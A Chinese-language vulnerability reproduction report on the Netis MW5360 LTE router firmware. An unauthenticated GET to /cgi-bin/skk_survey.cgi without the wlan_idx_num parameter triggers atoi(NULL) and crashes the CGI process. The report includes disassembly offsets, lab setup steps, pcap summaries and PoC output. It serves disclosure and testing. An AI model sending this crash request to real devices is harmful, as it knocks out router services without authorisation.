# VULN-mw5360-40-nullderef-skksurvey —— Netis MW5360 V1.0.1.7563 skk_survey.cgi 缺 wlan_idx_num 字段即空指针解引用崩溃（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE），`IGD_CGI_FUN_MAP` 第 2 项 `skk_survey.cgi` → handler `skk_survey`（0x419920，flags=0x2，免登录）
- 类型：CWE-476 空指针解引用 —— `get_form_value(params, "wlan_idx_num")` 在字段缺失时返回 `NULL`，
  handler 不做判空直接把它交给 `atoi()`（调用点 0x419974）
- 触发：未认证 GET `/cgi-bin/skk_survey.cgi`（不带 `wlan_idx_num` 参数）
- 可观察现象（对照 → 触发）：
  - 对照：`GET skk_survey.cgi?wlan_idx_num=0` → HTTP 200 空 body，约 16.1 s 后才返回
    （本 lab 无射频，getSiteSurvey 的 ioctl 循环重试 16 次后 "scan request timeout!"，返回 -1），
    boa.log 无崩溃行
  - 触发：`GET /cgi-bin/skk_survey.cgi` → HTTP 200 **空 body**（约 0.04 s，CGI 子进程在写响应前已死），
    `/var/log/boa.log` 新增 `./skk_survey.cgi(segv_handler+0x40)[0x4071d0]`（segv 行 0 → 1）；
    `GET /login.html` 仍 200（boa 自身存活）
- 证据（本目录）：
  - `evidence/VULN-mw5360-40-nullderef-skksurvey.pcap` —— 66 帧真实抓包，sha256
    `75362c3d90f1c7d43571c38f9f1b7fb830daaddc30f5fb1d1401676d29cfef18`
  - `poc/vuln-mw5360-40-nullderef-skksurvey.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证、单请求、稳定 SIGSEGV 打掉 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（只计稳定崩溃的 A:H；空指针解引用未体现可控写，不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何会话 Cookie：PoC 全程未带 `Cookie`，触发前用 `skk_get.cgi` 的 `routerState` 确认
  `login_flag=0`（未登录态）。`skk_survey.cgi` 在 `IGD_CGI_FUN_MAP` 里 flags=0x2（免登录位）。
- 不需要非默认配置：容器出厂 MIB 即可。
- 哪一层被卡住：`get_form_value`（0x407728）在参数链表里找不到字段时返回 `NULL`；`skk_survey`
  在 0x419970 直接 `lw $a0, 0x4c($fp)`（=NULL）后 `jal atoi`（0x419974），MIPS 上读地址 0 →
  SIGSEGV → 二进制自带的 `segv_handler`（0x4071d0）写一行
  `./skk_survey.cgi(segv_handler+0x40)[0x4071d0]` 到 `/var/log/boa.log`，CGI 子进程退出，boa 继续服务。
- 与已交付条目的关系：本条与 VULN-39（`login_app.cgi` 缺 password 字段 → `strcmp(NULL, ...)`）
  同属“缺参 NULL 解引用”这一类，但 CGI 端点、handler 与代码位置都不同
  （`skk_survey` 0x419920 / `atoi(NULL)` @0x419974 对 `login_app` 0x421a1c / `strcmp(NULL, ...)` @0x421a8c），
  两条各自可被单独的未认证请求触发；此前没有任何已登记条目覆盖 `skk_survey.cgi` 的缺参路径。
- 未验证：真实设备；有射频环境下 `getSiteSurvey` 成功后的 cJSON 路径（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （`docker images` 自发现，tag `:1.0.1.7563`；镜像命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563.bin`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器启动：`docker run -itdP --name mw5360_noauth2_11 netis-mw5360:1.0.1.7563`（镜像名按
  `docker images` 自发现，tag `:1.0.1.7563`），`docker port mw5360_noauth2_11 80/tcp` 得宿主端口 56534
- 容器内观测（lab 特有）：`docker exec mw5360_noauth2_11 /hostbin/busybox sh -c "cat /var/log/boa.log"`
  读取崩溃行（qemu 的 stderr 也写在同一文件）。真实设备上对应的是进程/内核崩溃日志。
  PoC 通过 `docker ps` 按端口反查容器名，属于 lab 辅助步。

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起全新容器（基线要求：boa.log 无 segv_handler 行）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E ':1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_noauth2_11 "$IMG"
PORT=$(docker port mw5360_noauth2_11 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200

# 2) 手动跑 PoC（约 17 s：其中对照组 wlan_idx_num=0 要等 16 s 的 ioctl 循环）
python3 poc/vuln-mw5360-40-nullderef-skksurvey.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（另一个全新容器）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-40-nullderef-skksurvey.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-40-nullderef-skksurvey \
    --iface lo0 --capture-port $PORT2 --max-secs 60 --timeout 90 --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-40-nullderef-skksurvey.pcap`，66 帧，sha256
  `75362c3d90f1c7d43571c38f9f1b7fb830daaddc30f5fb1d1401676d29cfef18`
- 本次运行 nonce：`RV-9dfec35848226c44b77fb68b`（4 个请求都带 `X-Repro-Nonce` 头，
  PCAP 原始字节里可检索到 4 次，repro-verify 已校验）
- 逐流摘要（`tshark -d tcp.port==56534,http -Y http`，帧号 / 相对时间）：
  - frame 5 t=0.00: `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState`
    → frame 25 t=0.045: 200（`login_flag`:`0`，未登录）
  - frame 33 t=0.050: `GET /cgi-bin/skk_survey.cgi?wlan_idx_num=0`（对照）
    → frame 39 t=16.123: 200（16.07 s 的 ioctl 循环；空 body）
  - frame 47 t=16.199: `GET /cgi-bin/skk_survey.cgi`（触发，无 `wlan_idx_num` 字段）
    → frame 50 t=16.222: 200，body **为空**（0.02 s 就返回）
  - frame 59 t=16.282: `GET /login.html` → frame 61: 200（5107 字节，boa 仍活着）
  - 全部从 127.0.0.1 临时端口发往 127.0.0.1:56534

### 5.2 关键响应 / 日志

PoC 在本条抓包 run 上的输出（同 nonce）：

```
[PASS] baseline: boa.log has no segv_handler line: segv_lines=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie): HTTP 200 login_flag=0
[PASS] control: GET skk_survey.cgi?wlan_idx_num=0 -> HTTP 200, no segv, no crash: HTTP 200 body='' segv_lines=0 elapsed=16.1s
trigger GET /cgi-bin/skk_survey.cgi -> HTTP 200 body='' new_segv=['./skk_survey.cgi(segv_handler+0x40)[0x4071d0]'] elapsed=0.04s
[PASS] trigger: GET skk_survey.cgi (no wlan_idx_num field) returns HTTP 200 empty body: HTTP 200 body='' elapsed=0.04s
[PASS] trigger: boa.log gains one ./skk_survey.cgi(segv_handler+0x40)[0x4071d0] line: segv_lines 0->1 new=['./skk_survey.cgi(segv_handler+0x40)[0x4071d0]']
[PASS] after: /login.html still answers 200 (boa alive): HTTP 200
```

### 5.3 静态依据（netis.cgi.mips）

- `IGD_CGI_FUN_MAP` 0x43a8c0 第 2 项：`skk_survey.cgi` → 0x419920，flags=2（免登录）。
- `skk_survey`（0x419920）：
  - 0x419958–0x41996c：`lw $a0, 0xfc($fp)`（params 链表）、`a1 = "wlan_idx_num"`（串在 0x4284d0）、
    `jal get_form_value`（0x407728）、`sw $v0, 0x4c($fp)`；
  - 0x419970–0x419974：`lw $a0, 0x4c($fp)`（无判空）、`jal atoi`（PLT 0x42a450）→ atoi(NULL)；
  - 字段存在时：0x419980 起若值非 0 则减 5；0x419998 `sprintf(fp+0x84, "wlan%d", idx)`（串 0x4284e0）；
    0x4199b4 `calloc(1, 0x2c04)`；0x4199e8 `getSiteSurvey(idx, buf)`（PLT 0x429bd0）→ 失败（返回非 0）则
    0x41a1fc 释放后返回 -1（HTTP 200 空 body，不崩溃）。
- `get_form_value`（0x407728）字段缺失返回 0（NULL）——同一套判断在其它 handler 里都有显式 `bnez`
  判空（例如 `lte_sendDraftMsg` 0x41dee0、`lte_delmsg` 0x41d8c0），`skk_survey` 漏了。
- `segv_handler` 的落盘格式 `./<argv0>(segv_handler+0x40)[0x4071d0]` 直接出现在 boa.log。
- 本 lab 里 `getSiteSurvey` 的 ioctl 失败（boa.log：`[getSiteSurveyRequest:588] ioctl failed. errno=25` /
  `Site-survey request failed!` / 循环 16 次后 `scan request timeout!`）——对应 16 s 的对照耗时。

### 5.4 MANIFEST 登记

`repro-verify.sh ... --update-manifest` 写入：verdict=PASS、pcap 帧数 66、pcap_sha256
`75362c3d90f1c7d43571c38f9f1b7fb830daaddc30f5fb1d1401676d29cfef18`、
nonce `RV-9dfec35848226c44b77fb68b`、verified_at 由脚本生成。

## 6. 对照表

| # | 请求 | 参数 | HTTP | body | 耗时 | boa.log segv 行 |
|---|---|---|---|---|---|---|
| 1 | GET skk_get.cgi?app=routerState | 无 Cookie | 200 | login_flag=0 | 0.05 s | 0 |
| 2 | GET skk_survey.cgi | `wlan_idx_num=0` | 200 | 空 | 16.1 s | 0 |
| 3 | GET skk_survey.cgi | 无 `wlan_idx_num` 字段 | 200 | 空 | 0.04 s | **+1** `./skk_survey.cgi(segv_handler+0x40)[0x4071d0]` |
| 4 | GET login.html | — | 200 | 5107 字节 | 0.01 s | 不变（boa 存活） |

第 2 行与第 3 行的区分点：对照组走完正常路径（getSiteSurvey ioctl 循环 16 s 后返回 -1，无崩溃行），
触发行在 0.04 s 内结束并新增崩溃行。

## 7. 没测的部分

- 没在真实设备上验证；`/var/log/boa.log` 的观测依赖 lab 镜像的 `docker exec`。
- 没有尝试把空指针解引用转成可控写/代码执行：`atoi(NULL)` 的读地址固定为 0，
  不提供可控内存访问，不声称 RCE。
- 没有测试“wlan_idx_num 字段存在但取值为空串/非数字”的路径（atoi("")=0 走正常路径，不崩溃）；
  也没有枚举同一缺参空指针模式在其它 handler 里是否也存在（本轮只测 `skk_survey`）。
- 有射频环境下 `getSiteSurvey` 成功后的 cJSON 组装路径（0x419a34 起）没有覆盖——本 lab 的 ioctl
  永远 errno=25，走不到那一段。
